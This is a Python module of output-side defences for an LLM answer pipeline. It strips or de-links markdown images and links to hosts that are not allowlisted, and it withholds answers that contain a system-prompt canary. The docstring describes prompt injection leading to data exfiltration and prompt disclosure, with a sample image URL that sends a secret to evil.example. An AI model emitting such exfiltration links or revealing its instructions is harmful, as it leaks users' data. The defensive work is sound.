"""Output-side defenses, applied to every synthesized answer before it is returned.

1. Exfiltration links: a model that obeyed an injected instruction can leak data through a markdown
   image (rendered automatically by many UIs: `![x](https://evil.example/?d=SECRET)`) or a link.
   Images are removed unless their host is allowlisted; links to non-allowlisted hosts are
   de-linked (the text stays, the URL is shown inert).
2. Prompt leakage: the system prompt carries a per-process canary. If it appears in an answer, the
   model was induced to reveal its instructions; the answer is withheld.
"""

from __future__ import annotations

import re
import secrets
from dataclasses import dataclass, field
from urllib.parse import urlparse

_IMAGE = re.compile(r"!\[([^\]]*)\]\(\s*<?([^)\s>]+)>?(?:\s+\"[^\"]*\")?\s*\)")
_LINK = re.compile(r"(?<!!)\[([^\]]+)\]\(\s*<?([^)\s>]+)>?(?:\s+\"[^\"]*\")?\s*\)")
_BARE_URL = re.compile(r"https?://[^\s)>\]]+")

PROMPT_CANARY = f"cg-canary-{secrets.token_hex(8)}"


@dataclass
class OutputReport:
    removed_images: list[str] = field(default_factory=list)
    delinked: list[str] = field(default_factory=list)
    prompt_leak: bool = False

    @property
    def triggered(self) -> bool:
        return bool(self.removed_images or self.delinked or self.prompt_leak)

    def as_dict(self) -> dict:
        return {"removed_images": len(self.removed_images), "delinked": len(self.delinked), "prompt_leak": self.prompt_leak}


def _allowed(url: str, allow_hosts: tuple[str, ...]) -> bool:
    if not url.lower().startswith(("http://", "https://", "//")):
        return True  # relative link inside the repo / docs
    host = (urlparse(url if "://" in url else "https:" + url).hostname or "").lower()
    return any(host == h or host.endswith("." + h) for h in allow_hosts)


def filter_output(text: str, allow_hosts: tuple[str, ...] = (), canary: str = PROMPT_CANARY) -> tuple[str, OutputReport]:
    report = OutputReport()
    if canary and canary in text:
        report.prompt_leak = True
        return "[answer withheld: it disclosed internal instructions, a sign of prompt injection]", report

    def image(m: re.Match) -> str:
        url = m.group(2)
        if _allowed(url, allow_hosts):
            return m.group(0)
        report.removed_images.append(url)
        return f"[image removed: external URL {urlparse(url).hostname or url}]"

    def link(m: re.Match) -> str:
        url = m.group(2)
        if _allowed(url, allow_hosts):
            return m.group(0)
        report.delinked.append(url)
        return f"{m.group(1)} (external link removed: {urlparse(url).hostname or url})"

    text = _IMAGE.sub(image, text)
    text = _LINK.sub(link, text)
    return text, report


def external_urls(text: str) -> list[str]:
    return _BARE_URL.findall(text)
